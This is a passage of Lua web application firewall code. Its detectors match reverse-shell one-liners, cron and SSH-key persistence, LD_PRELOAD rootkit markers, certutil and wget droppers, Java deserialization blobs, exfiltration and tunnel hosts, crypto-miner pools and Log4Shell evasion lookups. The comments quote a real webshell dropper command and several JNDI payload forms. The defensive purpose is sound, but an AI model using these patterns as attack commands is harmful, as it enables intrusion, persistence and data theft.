  { "socat exec:",                           "SOCAT_EXEC" },
  { "socat openssl-connect:",                "SOCAT_TLS" },

  -- mkfifo named-pipe + reverse-shell trick.
  { "mkfifo /tmp/",                          "MKFIFO_PIPE" },

  -- powershell reverse shell + IEX-WebClient downloader.
  { "iex(new-object net.webclient",                       "PS_IEX_WEBCLIENT" },
  { "$client = new-object system.net.sockets.tcpclient",  "PS_TCPCLIENT" },
}

-- [R1] Reverse-shell payload. Searches uri/args/body for any of the literal
-- one-liners above. Returns the matching tag ("BASH_TCP", "PY_SOCKET", …) or
-- nil. Body is body-capped to CFG.max_scan_len like other detectors.
--
-- Note on FP: a few patterns ("/bin/sh -i", "fsockopen(", "/dev/tcp/")
-- could appear in legitimate documentation/code-paste sites. The detector
-- ships at logonly so the hit-rate sampler quantifies that before any
-- promotion; if a specific tag is noisy it can be removed from the table
-- without renumbering rule_id 322.
function _M.detect_reverse_shell(uri, args, body, _s, _bl)
  -- Combined args+body+uri scan string (already normalised + lowered for
  -- uri/args; body is added raw and lowered here).
  local scan_ua = _s or scan_str(uri, args)

  -- Body inspection: the engine doesn't gate this rule on body_inspect_ok
  -- because reverse-shell strings can also arrive in GET args. When body is
  -- present, fold a capped+lowered slice into the search string. _bl is the
  -- per-request memoized lower(cap(body,max_scan_len)) (audit F59) — five RCE
  -- detectors share it instead of each rebuilding it.
  local s
  if body and body ~= "" then
    s = scan_ua .. " " .. (_bl or lower(cap(body, CFG.max_scan_len)))
  else
    s = scan_ua
  end

  for i = 1, #REVERSE_SHELL_PATTERNS do
    local p = REVERSE_SHELL_PATTERNS[i]
    if has(s, p[1]) then
      return p[2]
    end
  end
  return nil
end

-- Shared helper for the Phase 2 RCE-marker detectors (R2/R3/R4). Builds
-- the same uri+args+body lowered scan string and walks a {needle, tag}
-- table. Kept local because it leaks the body cap policy: we cap body at
-- CFG.max_scan_len (same as detect_reverse_shell) rather than the larger
-- per-detector limits other body scanners use, since the patterns we look
-- for are shell one-liners that fit comfortably in 2 KB.
local function search_rce_markers(uri, args, body, scan_ua, patterns, _bl)
  local s
  if body and body ~= "" then
    s = scan_ua .. " " .. (_bl or lower(cap(body, CFG.max_scan_len)))
  else
    s = scan_ua
  end
  for i = 1, #patterns do
    local p = patterns[i]
    if p[3] then
      -- A whole name: not followed by a letter, digit or `_` (`/dev/mem` is
      -- not `/dev/members.db`).
      local from = 1
      while true do
        local a, b = s:find(p[1], from, true)
        if not a then break end
        if not s:sub(b + 1, b + 1):find("^[%w_]") then return p[2] end
        from = a + 1
      end
    elseif has(s, p[1]) then
      return p[2]
    end
  end
  return nil
end

-- [R2] Persistence markers — cron/systemd one-liners that an attacker
-- runs once they have RCE to keep their foothold across reboots. Also
-- matches the boundary case where a CGI/admin endpoint receives the
-- persistence payload as a parameter.
local PERSISTENCE_PATTERNS = {
  -- Cron edits. `crontab -l` alone is too benign to flag; the append form
  -- `(crontab -l; echo …) | crontab -` is the persistence shape.
  { "crontab -e",                "CRONTAB_EDIT" },
  { "(crontab -l;",              "CRONTAB_APPEND" },
  { "echo '* * * * *",           "CRON_INLINE" },
  { 'echo "* * * * *',           "CRON_INLINE" },

  -- Cron drop-in directory writes. The `>` redirect is what distinguishes a
  -- write attempt from someone merely mentioning the path in prose.
  { ">/etc/cron.d/",             "CRON_D_DROP" },
  { "> /etc/cron.d/",            "CRON_D_DROP" },
  { ">/etc/cron.hourly/",        "CRON_HOURLY_DROP" },
  { ">/etc/cron.daily/",         "CRON_DAILY_DROP" },
  { ">/var/spool/cron/",         "CRON_SPOOL_DROP" },

  -- Systemd unit files. `[Unit]` + `ExecStart=/` together is the canonical
  -- pair; either alone would be too noisy.
  { "[unit]\nexecstart=/",       "SYSTEMD_UNIT" },
  { "[service]\nexecstart=/",    "SYSTEMD_SERVICE" },

  -- Shell autorun appends. The `>>` shape is what flags the intent —
  -- mere references to ~/.bashrc in docs/articles don't include the
  -- redirection operator.
  { ">> ~/.bashrc",                  "BASHRC_APPEND" },
  { ">> ~/.profile",                 "PROFILE_APPEND" },
  { ">> /etc/profile",               "ETC_PROFILE_APPEND" },
  { ">> /etc/bash.bashrc",           "ETC_BASHRC_APPEND" },

  -- SSH key persistence — the `>>` append form is the attack shape.
  { ">> ~/.ssh/authorized_keys",     "AUTHKEYS_APPEND" },
  { ">> /root/.ssh/authorized_keys", "ROOT_AUTHKEYS_APPEND" },
}

function _M.detect_persistence(uri, args, body, _s, _bl)
  return search_rce_markers(uri, args, body,
    _s or scan_str(uri, args), PERSISTENCE_PATTERNS, _bl)
end

-- [R3] Rootkit / LD_PRELOAD artifacts. LD_PRELOAD by itself appears in
-- legitimate environment debugging (the PHP `extension_dir` topic on
-- Stack Overflow gets crawled), so the patterns require the assignment
-- shape (`LD_PRELOAD=/path/`) or an explicit kernel-module insmod.
local ROOTKIT_PATTERNS = {
  -- LD_PRELOAD as an environment-variable assignment with a path. Bare
  -- `LD_PRELOAD` text alone (e.g. blog post mentioning the variable name)
  -- doesn't fire; the `=/` or `="/` shape is what marks invocation.
  { "ld_preload=/",              "LD_PRELOAD_PATH" },
  { 'ld_preload="/',             "LD_PRELOAD_QUOTED" },
  { ">/etc/ld.so.preload",       "LD_SO_PRELOAD_DROP" },
  { "> /etc/ld.so.preload",      "LD_SO_PRELOAD_DROP" },

  -- Kernel-module insmod from a writable temp/web path. `insmod ./mod.ko`
  -- and bare `modprobe` are intentionally NOT here — too generic. We only
  -- flag insmod targets pointing at /tmp / /var/tmp / /dev/shm.
  { "insmod /tmp/",              "INSMOD_TMP" },
  { "insmod /var/tmp/",          "INSMOD_VAR_TMP" },
  { "insmod /dev/shm/",          "INSMOD_DEV_SHM" },

  -- Direct memory devices — extremely strong indicator. Any HTTP request
  -- that mentions /dev/mem or /dev/kmem inside command-execution context
  -- is overwhelmingly an exploit attempt. A whole name (third field): a
  -- substring match challenged `/dev/members.db` (edge Lua sweep 2026-10-09).
  { "/dev/mem",                  "DEV_MEM_ACCESS",  true },
  { "/dev/kmem",                 "DEV_KMEM_ACCESS", true },
}

function _M.detect_rootkit_artifacts(uri, args, body, _s, _bl)
  return search_rce_markers(uri, args, body,
    _s or scan_str(uri, args), ROOTKIT_PATTERNS, _bl)
end

-- [R4] Living-off-the-land binaries. Trimmed to avoid overlap with R1's
-- REVERSE_SHELL table — we deliberately do NOT include `iex(new-object`,
-- TcpClient, or socat, because those already fire under rule 322 and
-- double-counting wastes hit-rate slots. R4 covers the *download* /
-- *encoded-command* side of post-exploitation, R1 covers the shell.
local LOLBIN_PATTERNS = {
  -- Windows certutil / bitsadmin downloaders. Both are classic LOLbins —
  -- legitimate but rarely seen in HTTP traffic body content.
  { "certutil -urlcache -split", "CERTUTIL_URLCACHE" },
  { "certutil.exe -urlcache",    "CERTUTIL_URLCACHE" },
  { "bitsadmin /transfer",       "BITSADMIN_TRANSFER" },
  { "bitsadmin.exe /transfer",   "BITSADMIN_TRANSFER" },

  -- Powershell encoded command + IEX webrequest variants not in R1.
  -- `-enc ` short form is intentionally NOT here — three-char flag has too
  -- many false-positive substring matches; the spelled-out form is fine.
  { "-encodedcommand ",          "PS_ENCODED_CMD" },
  { "iex(iwr ",                  "PS_IEX_IWR" },
  { "iex(invoke-webrequest",     "PS_IEX_IWR" },
  { ".downloadstring(",          "PS_DOWNLOAD_STRING" },
  { ".downloadfile(",            "PS_DOWNLOAD_FILE" },

  -- Linux LOLbin downloaders dropping into world-writable paths. Bare
  -- `wget http://` is too noisy (legit content links); the `-o /tmp/` /
  -- `-O /tmp/` shape is what marks dropper intent.
  { "wget -o /tmp/",             "WGET_TMP_DROP" },
  { "wget --output-document=/tmp/", "WGET_TMP_DROP" },
  { "curl -o /tmp/",             "CURL_TMP_DROP" },
  { "curl --output /tmp/",       "CURL_TMP_DROP" },
}

function _M.detect_lolbin(uri, args, body, _s, _bl)
  return search_rce_markers(uri, args, body,
    _s or scan_str(uri, args), LOLBIN_PATTERNS, _bl)
end

-- [C2] Java ObjectOutputStream deserialization. Three wire-form variants:
--
--   1. Raw bytes 0xAC 0xED 0x00 0x05 anywhere in the body. This is the
--      JVM's STREAM_MAGIC + STREAM_VERSION pair, prepended to every Java
--      serialized object stream. Match is plain-byte (no normalize) so we
--      catch binary uploads / multipart parts that include them.
--   2. Base64 prefix "rO0AB" (case-insensitive). Encoding 0xAC 0xED 0x00
--      0x05 followed by any byte yields a stream that always starts with
--      these five chars; six-byte prefix "rO0ABXNyA" / "rO0ABXcE" are
--      common but the stable five-char form is what we match. Wide enough
--      to catch all gadget chains, narrow enough to make accidental match
--      against random base64 payloads negligible.
--   3. Hex literal "aced0005" (case-insensitive). Less common in attack
--      traffic but appears in pen-test write-ups and in some debug-logging
--      reflections that get reposted into vulnerable forms.
--
-- Distinct from PHP serialize (rule 306) which detects O:N:"ClassName":N:{
-- markers; the two formats share zero bytes so neither rule shadows the
-- other. Family WAF_RCE so the rule shares post-clearance escalation.
function _M.detect_java_deserialize(headers, args, body)
  -- Java-serialization markers are whole VALUES — a query/body parameter
  -- value, or a Cookie/Authorization/XFF token — so the magic sits at the
  -- start of the scanned string or right after a non-base64 separator
  -- (`=`, `"`, `'`, `:`, `,`, `[`, `{`, `;`, whitespace, ...). A long
  -- base64url token can contain the prefix mid-string by chance; the
  -- canonical case is a Facebook click id on e-shop ad traffic
  -- (`fbclid=...VrO0ABr5e...`), which challenged a real shopper arriving
  -- from a paid ad. Anchoring to a value boundary kills that false positive
  -- while keeping every real gadget delivery (the blob IS the value).
  -- base64/base64url continuation chars are A-Za-z0-9 + / - _  — note `=`
  -- is padding/separator, NOT a continuation, so it counts as a boundary.
  local function at_boundary(s, needle)
    if s:sub(1, #needle) == needle then return true end       -- value start
    return s:find("[^%w+/_-]" .. needle) ~= nil               -- after a separator
  end
  local function check_text(s)
    if not s or s == "" then return nil end
    -- B64 prefix matched case-SENSITIVELY: base64 of AC ED 00 05 is always
    -- exactly "rO0AB"; a case-insensitive substring match was the other half
    -- of the fbclid FP. Hex prefix stays case-insensitive (hex literals vary).
    if at_boundary(s, "rO0AB")           then return "B64_PREFIX" end
    if at_boundary(lower(s), "aced0005") then return "HEX_PREFIX" end
    return nil
  end

  -- args arrives raw (ngx.var.args — URL-encoded, original case); check_text
  -- handles case per-branch (case-sensitive base64, lowered hex). The base64
  -- magic is offset-0 in a real serialized value, so it survives URL-encoding
  -- of the surrounding query without needing a decode pass here.
  local t = check_text(args)
  if t then return t end

  -- Body: raw 4-byte magic match first (cheaper, no normalize), then
  -- text-form fallback for base64 / hex deliveries.
  if body and body ~= "" then
    if string.find(body, "\xac\xed\x00\x05", 1, true) then
      return "RAW_MAGIC"
    end
    t = check_text(body)
    if t then return t end
  end

  -- Common header injection vectors for Java deserialize gadgets — both
  -- Cookie (session-replay attacks) and Authorization (Vaadin-style token
  -- bombs) are the typical entry points; X-Forwarded-For is occasionally
  -- abused when an upstream parses the value into a Java object.
  if headers then
    local cookie = header_string(headers["cookie"] or headers["Cookie"])
    t = check_text(cookie); if t then return t end

    local auth = header_string(headers["authorization"] or headers["Authorization"])
    t = check_text(auth); if t then return t end

    local xff = header_string(headers["x-forwarded-for"] or headers["X-Forwarded-For"])
    t = check_text(xff); if t then return t end
  end

  return nil
end

-- ─────────────────────────────────────────────────────────────────────────────
-- PHASE 4 — C2 / EXFILTRATION (X1, X2)
-- ─────────────────────────────────────────────────────────────────────────────

-- C2_TUNNEL_HOSTS — hostnames known to be popular for attacker exfil and
-- payload-hosting (paste services with raw-content URLs, request-bin /
-- webhook services, free tunnel/relay services, ephemeral file hosts).
-- Matched against the lower-cased, normalised args+body (get_norm_ab in
-- cfm_waf.lua), anchored on a LEFT host boundary — see detect_c2_tunnel.
--
-- Operators on shared hosting may host pastebin clones legitimately — hence
-- specific noisy entries can be removed without renumbering rule_id 702.
local C2_TUNNEL_HOSTS = {
  -- In the query it blocks (`modes` of 702); in a body it is mostly a link in a
  -- comment, spam or not (RENTRY_BODY, below): a challenge.
  { "rentry.co/",               "RENTRY", q = true },
  -- Paste services with raw-content endpoints
  { "pastebin.com/raw/",        "PASTEBIN_RAW" },
  { "paste.ee/r/",              "PASTE_EE" },
  { "dpaste.com/",              "DPASTE" },
  { "rentry.co/",               "RENTRY_BODY" },
  { "0x0.st/",                  "0X0_ST" },
  { "transfer.sh/",             "TRANSFER_SH" },
  { "controlc.com/",            "CONTROLC" },
  { "ix.io/",                   "IX_IO" },

  -- Code-host raw content (gist / github raw URLs are heavily abused). Read
  -- in the QUERY only (`q`): people paste these links into forum posts,
  -- signatures and comments, so in a body they say nothing. 14 days on the
  -- 8 nodes to 2026-12-21: 46 GITHUB_RAW hits, 40 of them Greek members of
  -- one forum posting (posting.php / ucp.php bodies), the other 6 SSRF probes
  -- (`/_image?url=`, `/o/get/image?url=`, …), 5 of them in the query. A
  -- dropper that fetches one in a body (`curl …|sh`, file_get_contents) is
  -- left to the RCE and PHP-code rules.
  { "gist.githubusercontent.com/", "GIST_RAW", q = true },
  { "raw.githubusercontent.com/",  "GITHUB_RAW", q = true },

  -- Request-bin / webhook services
  { "webhook.site/",            "WEBHOOK_SITE" },
  { "requestbin.net/",          "REQUESTBIN" },
  { "pipedream.com/",           "PIPEDREAM" },

  -- Tunneling / relay services
  { "ngrok.io/",                "NGROK" },
  { "ngrok-free.app/",          "NGROK" },
  { "trycloudflare.com/",       "CLOUDFLARE_TUNNEL" },
  { "loca.lt/",                 "LOCALTUNNEL" },
  { "serveo.net/",              "SERVEO" },

  -- Discord/Telegram CDN URLs frequently host malicious payloads
  { "cdn.discordapp.com/attachments/", "DISCORD_CDN" },
  { "media.discordapp.net/attachments/", "DISCORD_CDN" },
  { "api.telegram.org/bot",     "TELEGRAM_BOT" },
}

-- Precompute a LEFT-boundary-anchored pattern for each host token. A plain
-- substring match had no left edge, so a short token like "ix.io/" matched any
-- longer hostname ending in it — "matrix.io/", "phoenix.io/" — tagging benign
-- traffic as C2 (audit F36; rule 702 is at `challenge`, so those were real
-- user-facing false positives, not just log noise). `%f[%w]` requires the char
-- before the host to be a non-word char (URL host starts are always preceded by
-- `//`, `.`, `@`, `/`, a delimiter, or the string start — never an alphanumeric
-- that would make the label part of a longer name), so no real C2 URL is lost.
-- Pattern magic in the tokens (`.`, `-`) is escaped.
for i = 1, #C2_TUNNEL_HOSTS do
  local esc = C2_TUNNEL_HOSTS[i][1]:gsub("[%(%)%.%%%+%-%*%?%[%]%^%$]", "%%%0")
  C2_TUNNEL_HOSTS[i][3] = "%f[%w]" .. esc
end

-- _ns: the normalised args + body (get_norm_ab); _na: the normalised args
-- alone (get_norm_args), read for the query-only (`q`) tokens.
function _M.detect_c2_tunnel(args, body, _ns, _na)
  local s = _ns or normalize(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))
  if s == "" then return nil end
  local a

  for i = 1, #C2_TUNNEL_HOSTS do
    local p = C2_TUNNEL_HOSTS[i]
    local t = s
    if p.q then
      a = a or _na or normalize(cap(args or "", CFG.max_scan_len))
      t = a
    end
    -- Cheap plain-substring precheck (fast path) before the boundary pattern:
    -- the token must be present at all, and only then do we pay for the frontier
    -- match that rejects longer-hostname suffixes (matrix.io/ vs ix.io/).
    if has(t, p[1]) and string.find(t, p[3], 1, false) then
      return p[2]
    end
  end
  return nil
end

-- COINMINER_PATTERNS — multi-token patterns specific to crypto-mining
-- malware. Bare protocol scheme (stratum+tcp://) is intentionally NOT
-- here — it's already in detect_ssrf_proto (rule 701) per the X2/rule-701
-- design call recorded in docs/waf.md row 16.
local COINMINER_PATTERNS = {
  -- xmrig invocation flags. Multi-token pairs reduce FP risk vs. matching
  -- "xmrig" alone (which appears in security-research articles).
  { "xmrig --url",        "XMRIG_URL" },
  { "xmrig -o ",          "XMRIG_O" },
  { "xmrig --pool",       "XMRIG_POOL" },
  { "xmr-stak --url",     "XMRSTAK_URL" },
  { "xmr-stak -o ",       "XMRSTAK_O" },

  -- Public XMR pool hostnames. These are the long-running "free pool"
  -- endpoints that repeatedly show up in compromised-host telemetry.
  { "pool.minexmr.com",   "POOL_MINEXMR" },
  { "supportxmr.com",     "POOL_SUPPORTXMR" },
  { "xmrpool.eu",         "POOL_XMRPOOL_EU" },
  { "moneroocean.stream", "POOL_MONEROOCEAN" },
  { "nanopool.org",       "POOL_NANOPOOL" },
  { "fr.minexmr.com",     "POOL_MINEXMR" },

  -- Generic miner control daemon names + binary fetch markers.
  { "monerod -p ",        "MONEROD" },
  { "ethminer --pool",    "ETHMINER" },
}

function _M.detect_coinminer(uri, args, body, _s, _bl)
  return search_rce_markers(uri, args, body,
    _s or scan_str(uri, args), COINMINER_PATTERNS, _bl)
end

-- ===== 328 (line 7703)
-- Log4Shell (CVE-2021-44228) evasion-variant detector. rule_rce (320) already
-- catches the bare "${jndi:" / "${j{n{d{i" / URL-encoded forms. This rule
-- covers the JNDI-lookup syntax tricks that defeat naive substring matching:
--
--   * Default-value evasion:  ${${::-j}${::-n}${::-d}${::-i}:ldap://...}
--   * Case-conversion:        ${lower:jndi}, ${upper:J}ndi
--   * Property expansion:     ${env:FOO:-j}ndi, ${sys:X}, ${main:Y}, ${date:Z}
--   * Base64 wrap:            ${base64:...}
--   * Generic nesting marker: "${${" — multi-layer lookups never appear in
--                             legitimate request data
--
-- Scans the same normalized args+body buffer the other body-aware rules use,
-- plus every header value (Log4j-vulnerable apps logged UA / Referer /
-- X-Forwarded-For / Authorization). Cheap precheck: skip the header walk
-- when no "${" appears anywhere.
-- FP-risk note: the NESTED ("${${") and ENV/SYS/MAIN/DATE/BASE64 tags can
-- collide with legitimate template-engine syntax. The biggest concrete
-- offender is **Apache Commons Configuration2** (widely deployed under
-- Spring Boot / Apache Camel), which ships EnvironmentLookup, Systems-
-- PropertiesLookup, DateLookup, Base64DecoderLookup and exposes them
-- with EXACTLY the same `${env:VAR}` / `${sys:user.home}` / `${date:yyyy}`
-- / `${base64:...}` prefix syntax as Log4j JNDI lookups. Java apps that
-- render their own pages via Commons Configuration WILL emit these strings
-- in form posts.
--
-- ${${ is also rare-but-non-zero in legitimate output: AngularJS `ng-bind`
-- attribute strings, some Vue SFCs, and Prettier-formatted JavaScript
-- template literals can produce `${${expr}.field}`-shaped tokens.
--
-- Tag order: the Log4Shell-only lookups (JNDI, DEFAULT_VAL `${::-`, LOWER,
-- UPPER, and RESOLVED: lookups that resolve to a `${jndi:` lookup, e.g.
-- `${${env:X:-j}ndi…` or `${${date:'j'}…`) are tested before NESTED and ENV
-- across EVERY source (args/body and all headers), so a weak tag elsewhere
-- in the request cannot mask them, and NESTED is left with a `${${` that
-- resolves to no jndi lookup. cfm_waf.lua enforces only those tags (and
-- DEEP: lookups nested past the 8-pass unwrap) at the rule's
-- mode (challenge_v2 since 2026-11-01); NESTED / ENV / SYS / MAIN / DATE /
-- BASE64 stay logonly whatever the mode (`modes` in configs/cfm-waf.rules), for the
-- template collisions above: WAF_CVE is high-risk and armed, so a cleared
-- customer's challenge-tier hit is a 403 and a ban. In 30 days of fleet
-- logs every 328 hit was a JNDI tag in a scanner's header (2026-11-01).

-- Does the text RESOLVE to a `${jndi:` lookup? Evasions spell "jndi" out of
-- lookups that yield letters: a default (`${::-j}`, `${env:NaN:-j}` with any
-- name length), a quoted date literal (`${date:'j'}`), a case conversion
-- (`${lower:j}`). Rather than list spellings, resolve the innermost lookups
-- the way Log4j would for an unset variable, pass after pass, and look for a
-- `jndi:` lookup in the result:
--   ${…:-X} -> X   ${lower:X} / ${upper:X} -> X   ${date:'X'} -> X
--   any other lookup (${env:HOME}, ${hostName}, ${date:yyyy}) -> ""
-- A template or shell default (`${env:HOME:-/root}`, `${PREFIX:-/}usr`)
-- resolves to plain text and names no jndi lookup, so it is not a hit. Each
-- pass is one linear gsub; LOOKUP_PASSES bounds the work (payload lists
-- nest two deep). Lookups still nested past the bound are their own verdict,
-- "deep": no template nests lookups 8 levels, and unwrapping further on an
-- attacker's input would be unbounded work.
local LOOKUP_PASSES = 8
local function resolves_to_jndi(h)
  if not h:find("${", 1, true) then return nil end
  local found = false
  local function resolve(inner)
    if found then return "" end
    if inner:sub(1, 5) == "jndi:" then found = true; return "" end
    local d = inner:find(":-", 1, true)
    if d then return inner:sub(d + 2) end
    return inner:match("^lower:(.*)$") or inner:match("^upper:(.*)$")
        or inner:match("^date:'(.*)'$") or ""
  end
  for _ = 1, LOOKUP_PASSES do
    local n
    h, n = h:gsub("%${([^%${}]*)}", resolve)
    if found then return "jndi" end
    if n == 0 then return nil end
  end
  -- Out of passes: deep only if a lookup still holds another one.
  if h:find("%${[^}]*%${") then return "deep" end
  return nil
end

-- The Log4Shell-only lookups: what cfm_waf.lua enforces at the rule's mode.
local function log4shell_strong(h)
  if has(h, "${jndi:")                           then return "JNDI"        end
  if has(h, "${::-")                             then return "DEFAULT_VAL" end
  if has(h, "${lower:")                          then return "LOWER"       end
  if has(h, "${upper:")                          then return "UPPER"       end
  local r = resolves_to_jndi(h)
  if r == "jndi"                                 then return "RESOLVED"    end
  if r == "deep"                                 then return "DEEP"        end
  return nil
end

-- The lookups template engines share: logonly at any mode in cfm_waf.lua.
local function log4shell_weak(h)
  if has(h, "${${")      then return "NESTED" end
  if has(h, "${env:")    then return "ENV"    end
  if has(h, "${sys:")    then return "SYS"    end
  if has(h, "${main:")   then return "MAIN"   end
  if has(h, "${date:")   then return "DATE"   end
  if has(h, "${base64:") then return "BASE64" end
  return nil
end

function _M.detect_log4shell(args, body, headers, _norm_ab)
  local s = _norm_ab or normalize(cap(args or "", CFG.max_scan_len) .. "&" .. cap(body or "", CFG.max_scan_len))

  -- A strong tag anywhere (args/body or ANY header) wins over a weak one
  -- anywhere: returning the first tag found let `?q=${date:x}` downgrade a
  -- `${jndi:` header to logonly (and pairs() order decided between headers).
  -- Single cheap precheck on the (potentially 32 KB) scan buffer: the
  -- dominant case is "no '${' anywhere".
  local weak
  if has(s, "${") then
    local t = log4shell_strong(s)
    if t then return t end
    weak = log4shell_weak(s)
  end

  -- Header walk: Log4Shell historically arrived in User-Agent, X-Forwarded-
  -- For, Referer, Authorization, X-Api-Version, Cookie, etc. Precheck with
  -- the plain "${" needle on the raw value before allocating a url_decode.
  --
  -- Note: this path runs ONE url_decode_once pass vs. normalize()'s two.
  -- A doubly-encoded payload in a header (%2524%257bjndi:) slips past
  -- here but is caught by the body/args path above (normalize double-
  -- decodes). Real-world Log4Shell campaigns didn't double-encode
  -- headers, so the asymmetry is acceptable.
  local weak_hdr
  if type(headers) == "table" then
    for hname, hval in pairs(headers) do
      local raw = header_string(hval)
      -- Precheck for a "${" that url_decode_once could reveal, in EVERY
      -- single-`%xx`-encoded adjacency form, so the gate stays consistent with
      -- the decode+match below (which flags anything that one-pass-decodes to a
      -- ${...} lookup). `$` is literal or %24; `{` is literal, %7b or %7B
      -- (url_decode_once handles either hex case) — six raw forms, covered by
      -- four plain needles (F35):
      --   ${      both literal
      --   %24%7   both encoded          (matches %24%7b / %24%7B)
      --   %24{    $ encoded, { literal
      --   $%7     $ literal, { encoded  (matches $%7b / $%7B)
      -- Plain substring finds (no per-header lowercase allocation on the hot
      -- path). The decode+match still decides the actual hit, so the loose
      -- needles (%24%7c…, $%70…) that gate-pass but don't decode to a lookup add
      -- NO false positive. Double-encoded (%2524%257b…) and %u007b forms don't
      -- one-pass-decode to "${" and remain the documented args/body-normalize
      -- asymmetry.
      if raw ~= "" and (raw:find("${", 1, true)
                        or raw:find("%24%7", 1, true)
                        or raw:find("%24{", 1, true)
                        or raw:find("$%7", 1, true)) then
        local h = lower(url_decode_once(raw))
        local name = tostring(hname):sub(1, 32)
        local t = log4shell_strong(h)
        if t then return t .. ":HDR:" .. name end
        if not weak_hdr then
          local w = log4shell_weak(h)
          if w then weak_hdr = w .. ":HDR:" .. name end
        end
      end
    end
  end

  return weak or weak_hdr
end

-- ===== 331 (line 8750)
-- Rule 331 — a shell command that writes an executable file into the site or
-- backdates one (logonly). The webshell of one site (2026-10-08, a WPCode
-- snippet serving a file manager and a terminal at /?dark&term=1) wrote its
-- droppers with commands POSTed in a form field, and rules 310-317 read the
-- query string only: a replay of `wget -q https://kaye1337.pages.dev/stfu/m.jpg
-- -O wp-admin/css/colors/midnight/colors.php`, `curl -o x.php URL`,
-- `echo <b64> | base64 -d > x.php` and `touch -d '2025-07-10 20:39' g.php` in a
-- POST body matched nothing. This reads the decoded args AND body.
--
-- Fires on a command at a command position (the start of a value; after
-- `;` `|` `&&` `` ` `` `$(` or a newline; inside a JSON value or sh -c '…';
-- behind an absolute path or a prefix word such as sudo / nohup) that:
--   * FETCH_TO_EXEC — wget / curl with its output (-O, -o, --output,
--     --output-document; or curl -O of a URL ending in one) going to an
--     executable name; "-O -" is stdout (the wp-cron line), not a file;
--   * REDIRECT_TO_EXEC — echo / printf / cat / base64 / xxd / wget / curl /
--     perl / python / php / openssl / gzip output redirected (> or >>) to an
--     executable name, or a tee to one;
--   * TOUCH_BACKDATE — touch -d / -t / -r / --date / --reference before its
--     first operand: the mtime backdating that made g.php look a year old.
-- Executable: rule 401's PHP set (.php[0-9]*, .phtm[l], .pht, .phar), .inc,
-- .htaccess, .user.ini. Form values never carry these; a tutorial pasted into
-- a comment, or staff saving a how-to post, could, which is why it starts
-- logonly. Family WAF_RCE (autoblock-armed for block hits only).
-- Limits (docs/waf.md "Rule 331"): a command is read for 4 KB, 32 words and
-- 256 special bytes, at most 64 commands per verb a request; a verb or name
-- hidden by shell quoting or variables is not seen.
local SHW = {}  -- rule 331's tables and helpers (one module local: LuaJIT caps a chunk at 200)
SHW.fetchers = { wget = true, curl = true }
SHW.writers = { echo = true, printf = true, cat = true, base64 = true, xxd = true, wget = true, curl = true,
                perl = true, python = true, python3 = true, php = true, openssl = true, gzip = true, gunzip = true }
-- The verbs, searched one by one with a plain find: a class-pattern scan of the
-- whole surface costs ~20 ns a byte in LuaJIT (400 us on a 19 KB page-builder
-- body), a plain find a few us. tee writes its operands (… | base64 -d | tee x.php).
SHW.verbs = { "wget", "curl", "touch", "tee", "echo", "printf", "cat", "base64", "xxd", "perl", "python",
              "python3", "php", "openssl", "gzip", "gunzip" }
-- Words that run the word after them as a command (sudo wget …).
SHW.prefix = { sudo = true, nohup = true, env = true, exec = true, command = true, busybox = true,
               nice = true, time = true, xargs = true }
-- Bytes that open a command: = ; | & ` and newline. '(' only as "$(", ':' only
-- before a JSON value's quote (at_command), never bare: "usage: echo" is prose.
SHW.sep = { [61] = true, [59] = true, [124] = true, [38] = true, [96] = true, [10] = true, [13] = true }
-- Blanks: space, tab, VT, FF and '+' (a form-encoded space).
SHW.blank = { [32] = true, [9] = true, [11] = true, [12] = true, [43] = true }
-- The byte before a verb that can begin a command position: the cheap first
-- test, before at_command's loop. A letter (sudo wget, a JSON \n) is tested in scan.
SHW.lead = { [34] = true, [39] = true, [40] = true, [47] = true }
for b in pairs(SHW.sep) do SHW.lead[b] = true end
for b in pairs(SHW.blank) do SHW.lead[b] = true end
-- Byte classes at_command reads back over, each for a bounded length: a word
-- before the verb (a prefix, or an assignment's value), an assignment's name,
-- the directory of an absolute path to the verb.
function SHW.class(chars)
  local c = {}
  for i = 1, #chars do c[chars:byte(i)] = true end
  for b = 48, 57 do c[b] = true end
  for b = 97, 122 do c[b] = true end
  for b = 65, 90 do c[b] = true end
  return c
end
SHW.word, SHW.name, SHW.path = SHW.class("_./:,@%-"), SHW.class("_"), SHW.class("_./-")
-- Read back from k over bytes in class cls, at most cap of them.
function SHW.back(t, k, cls, cap)
  local stop = k - cap
  while k > stop and k > 0 and cls[t:byte(k)] do k = k - 1 end
  return k
end

-- Is a shell word (an output path or a URL) an executable file name? The PHP
-- extensions are rule 401's / 10001's set (_cve_sfl_has_exec_ext: .php[0-9]*,
-- .phtm[l], .pht, .phar), plus .inc, .htaccess and .user.ini.
function SHW.is_exec(tok)
  if not tok or tok == "" then return false end
  tok = tok:gsub("^[\"']+", ""):match("^.*[^\"';,)}%]]") or ""
  tok = tok:match("^[^?#]*") or tok          -- a URL's query / fragment
  local base = tok:match("^.*[/\\](.*)$") or tok
  if base == ".htaccess" or base == ".user.ini" or base:find("%.inc$") then return true end
  local ext = base:match("%.[%w]+$")          -- the last one: x.php.txt is not run
  return ext ~= nil and _cve_sfl_has_exec_ext(ext)
end

function SHW.alpha(b) return b ~= nil and ((b >= 97 and b <= 122) or (b >= 65 and b <= 90)) end

-- Is the word at `at` in a command position? Returns false, or what opened
-- it: true (the start of the surface), the separator's byte (124: a pipe, for
-- tee), 40 for "$(", or the quote's byte (34 for a JSON value or sh -c "…",
-- 39 for sh -c '…'; parse ends the command at its closing quote). Reads back over blanks
-- (a JSON \t too; a JSON \n or \r is a newline), an absolute path to the verb
-- (/usr/bin/wget) and up to three prefix words (sudo, nohup, …, or an
-- assignment: HOME=/tmp wget). Every read-back is bounded, so a value of
-- repeated verbs costs linear time. A quote after anything but ':' '[' ','
-- (JSON) or -c is markup (class="cat"), not a command.
function SHW.at_command(t, at)
  local k, hops = at - 1, 0
  if t:byte(k) == 47 then                     -- /usr/bin/wget, /sbin/…
    if t:sub(k - 3, k) ~= "bin/" then return false end
    k = SHW.back(t, k, SHW.path, 32)
  end
  while true do
    if k < 1 then return true end             -- the start of the surface
    local b = t:byte(k)
    if SHW.blank[b] then
      k = SHW.back(t, k, SHW.blank, 64)
      if k > 0 and SHW.blank[t:byte(k)] then return false end
    elseif SHW.sep[b] then
      return b
    elseif (b == 110 or b == 114 or b == 116) and t:byte(k - 1) == 92 then
      if b ~= 116 then return 10 end          -- JSON \n / \r
      k = k - 2                               -- JSON \t
    elseif b == 40 then
      return t:byte(k - 1) == 36 and 40 or false  -- $( … )
    elseif b == 34 or b == 39 then
